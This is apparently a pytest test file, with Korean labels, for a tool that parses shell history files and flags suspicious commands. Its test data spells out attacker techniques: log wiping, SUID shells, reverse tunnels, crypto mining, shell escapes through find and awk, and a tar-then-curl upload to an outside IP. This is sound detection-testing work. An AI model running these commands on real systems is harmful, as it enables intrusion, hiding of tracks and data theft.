"""명령 기록 살펴보기."""

import io
import re
import time

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab import history_log
from lab.any_tool import tool_for_file, tool_for_text
from lab.code_check import check_code
from lab.history_log import look_history, read_history, sample_history, unmeta
from lab.regex_check import LOOKS, judge
from lab.run_log import BORROWED

SECRET_LEFT, TYPED, TOUR, LEAVE = "명령에 적은 비밀 값이 남아 있음", "비밀번호를 명령 자리에 친 것으로 보임", "처음 온 사람처럼 서버를 둘러봄", "자료를 묶어 다른 곳으로 보냄"
HIDE, DOOR, SUID, TUNNEL, MINER, TEMP = "기록을 남기지 않거나 비움", "계정을 만들거나 관리자 묶음에 넣음", "누가 실행해도 주인의 권한으로 돌게 함", "안쪽 망을 훑거나 바깥으로 길을 냄", "남의 서버로 돈을 캐는 프로그램", "임시 폴더의 프로그램을 실행함"


def titles(*rows):
    return {f.title for f in look_history("\n".join(rows)).findings}


# 진짜 bash 5.2, zsh 5.9, fish 3.7이 남긴 파일의 모양
@pytest.mark.parametrize("text, kind, lines", [
    ("#1798276977\necho a\n#1798276978\ncat <<X\n한글\nX\n", "bash", ["echo a", "cat <<X\n한글\nX"]), ("echo a\nls\n", "bash", ["echo a", "ls"]),
    (": 1798276994:0;echo a\n: 1798276994:3;for i in 1\\\ndo echo $i\\\ndone\n", "zsh", ["echo a", "for i in 1\ndo echo $i\ndone"]), ("- cmd: echo a\\nls\n  when: 1798276996\n- cmd: ls\n  when: 1798276997\n  paths:\n    - a\n", "fish", ["echo a\nls", "ls"]),
    ("Get-Process\n$a = 1\nGet-ChildItem `\n  -Recurse\n", "PowerShell", ["Get-Process", "$a = 1", "Get-ChildItem \n  -Recurse"]), ("  501  ls\n  502  cd /srv\n  503  id\n", "history 명령의 결과", ["ls", "cd /srv", "id"]),
    ("  501  2026-12-26 09:00:01 ls\n  502  2026-12-26 09:00:09 cd /srv\n  503  2026-12-26 09:01:00 id\n", "history 명령의 결과", ["ls", "cd /srv", "id"]),
])
def test_shapes(text, kind, lines):
    name, done = read_history(text)
    assert (name, [d.line for d in done]) == (kind, lines)


def test_zsh_korean():
    said = "echo 한글 가나".encode()
    raw = b"".join(bytes([0x83, b ^ 32]) if 0x83 <= b <= 0xA2 else bytes([b]) for b in said)
    assert raw != said and unmeta(raw) == said


@pytest.mark.parametrize("line, expected", [
    ("mysql -u shop -pBread7Oven shop", {SECRET_LEFT}), ("mysql -u shop -p shop", set()), ('mysql -u shop -p"$PW" shop', set()), ("sudo find / -name mysql -print", set()), ("export API_TOKEN=Warm8Loaf", {SECRET_LEFT}), ("export API_TOKEN=$(cat t)", set()),
    ("curl -u kim:Warm8Loaf https://a.example/", {SECRET_LEFT}), ("docker run -u 1000:1000 a", set()), ("psql postgres://app:Warm8Loaf@db/app", {SECRET_LEFT}), ("grep token app.py", set()), ("tool --password Warm8Loaf", {SECRET_LEFT}), ("tool --password-file /run/x", set()),
    ("useradd minsu", {DOOR}), ("sudo usermod -aG docker minsu", {DOOR}), ("sudo usermod -aG audio minsu", set()), ("chmod u+s /tmp/bash", {SUID}), ("chmod 755 run.sh", set()), ("chmod 4755 /usr/local/bin/sh", {SUID}),
    ("export HISTFILESIZE=0", {HIDE}), ("set +o history", {HIDE}), ("> /var/log/auth.log", {HIDE}), ("make > build.log", set()), ("touch -r /etc/passwd /var/www/html/a.php", {HIDE}), ("touch -d yesterday a.txt", set()), ("journalctl --vacuum-time=1s", {HIDE}), ("journalctl --vacuum-time=30d", set()),
    ("nmap 10.0.0.0/24", {TUNNEL}), ("ssh -R 2222:localhost:22 a@b.example", {TUNNEL}), ("ssh a@b.example", set()), ("./xmrig -o stratum+tcp://a.example:3333", {MINER}), ("/tmp/setup --help", {TEMP}), ("/dev/shm/x", {TEMP}), ("ls /tmp/setup", set()), ("find . -exec sh -c 'gzip \"$1\"' _ {} \\;", set()),
])
def test_one_line(line, expected):
    assert titles("cd /srv", line) == expected


def test_typed_password():
    word = "Warm8" + "!Loaf"
    looked = look_history(f"ssh dana@a.example\n{word}\nls\n")
    assert [(f.title, f.frames) for f in looked.findings] == [(TYPED, [2])] and word not in repr(looked)
    assert titles("ls", word) == set() and titles("sudo ls", "git2-status") == set() and titles("ssh a@b", "./run-2.sh") == set()


def test_tour_and_leaving():
    tour = ["id", "uname -a", "cat /etc/passwd", "sudo -l", "ss -tlnp"]
    assert TOUR in titles(*tour) and TOUR not in titles(*tour[:4]) and TOUR not in titles(*[row for one in tour for row in [one, *["make"] * 9]])
    assert LEAVE in titles("tar czf a.tgz /srv", "ls", "curl -T a.tgz http://203.0.113.9/") and LEAVE not in titles("tar czf a.tgz /srv", "curl http://203.0.113.9/") and LEAVE not in titles("curl -T a.tgz http://203.0.113.9/")


@pytest.mark.parametrize("line, hit", [("find . -exec /bin/sh \\; -quit", True), ("find . -exec sh -p \\; -quit", True), ("find . -exec ./rename.sh {} \\;", False), ("find . -exec sh -c 'ls' \\;", False), ("awk 'BEGIN {system(\"/bin/sh\")}'", True), ("awk '{print system(\"date\")}'", False)])
def test_borrowed_shell(line, hit):
    assert bool(BORROWED.search(line)) is hit


def test_sample_and_files(client):  # noqa: F811
    text = sample_history()
    assert tool_for_text(text) == "history_log" and tool_for_file("bash_history.txt", b"ls\nid\n") == "history_log" and tool_for_file("ConsoleHost_history.txt", b"ls\n") == "history_log"
    page = send(client, "/logs/history", sample="1").get_data(as_text=True)
    assert "sev-높음" in page and "Bread7Oven" not in page and SECRET_LEFT in page
    said = "echo 한글 가나 && useradd a".encode()
    raw = b": 1798276994:0;" + b"".join(bytes([0x83, b ^ 32]) if 0x83 <= b <= 0xA2 else bytes([b]) for b in said) + b"\n"
    assert "한글 가나" in send(client, "/logs/history", file=(io.BytesIO(raw), ".zsh_history")).get_data(as_text=True)
    report = send(client, "/logs/history", text=text, format="txt")
    assert "attachment" in report.headers["Content-Disposition"] and "Bread7Oven" not in report.get_data(as_text=True)
    assert "붙여 넣거나" in send(client, "/logs/history", text="").get_data(as_text=True)


@pytest.mark.parametrize("text", ["", "  \n", "#1798276977\n#1798276978\n"])
def test_nothing(text):
    with pytest.raises(ValueError):
        look_history(text)


def test_rules_do_not_explode():
    for value in vars(history_log).values():
        for rule in value if isinstance(value, list) else [value]:
            if isinstance(rule, re.Pattern):
                risk = judge(rule.pattern, search=False)
                assert risk.level != "높음" or LOOKS in risk.notes, rule.pattern


def test_large_input_is_fast():
    start = time.time()
    for text in ("id\n" * 100_000, "#1798276977\n" + "a\n" * 100_000, ": 1798276994:0;a\\\n" * 50_000, "mysql -p" * 50_000, "curl " * 80_000, "tar c " * 80_000, "export A_TOKEN=" * 30_000, "\n".join(f"  {n}  ls" for n in range(80_000)), "ssh a\n" + "a1!" * 100_000):
        look_history(text)
    assert time.time() - start < 30


def test_ruby_open_with_a_folder():
    def found(line):
        return [(i.key, i.severity) for i in check_code(f'require "sinatra"\nget "/a" do\n  {line}\nend\n', lang="ruby").issues]
    assert found('open("lyrics/" + params[:name], &:read)') == [("traversal", "높음")] and found('open("lyrics/" + File.basename(params[:name]))') == [] and found('open("lyrics/a.txt")') == []
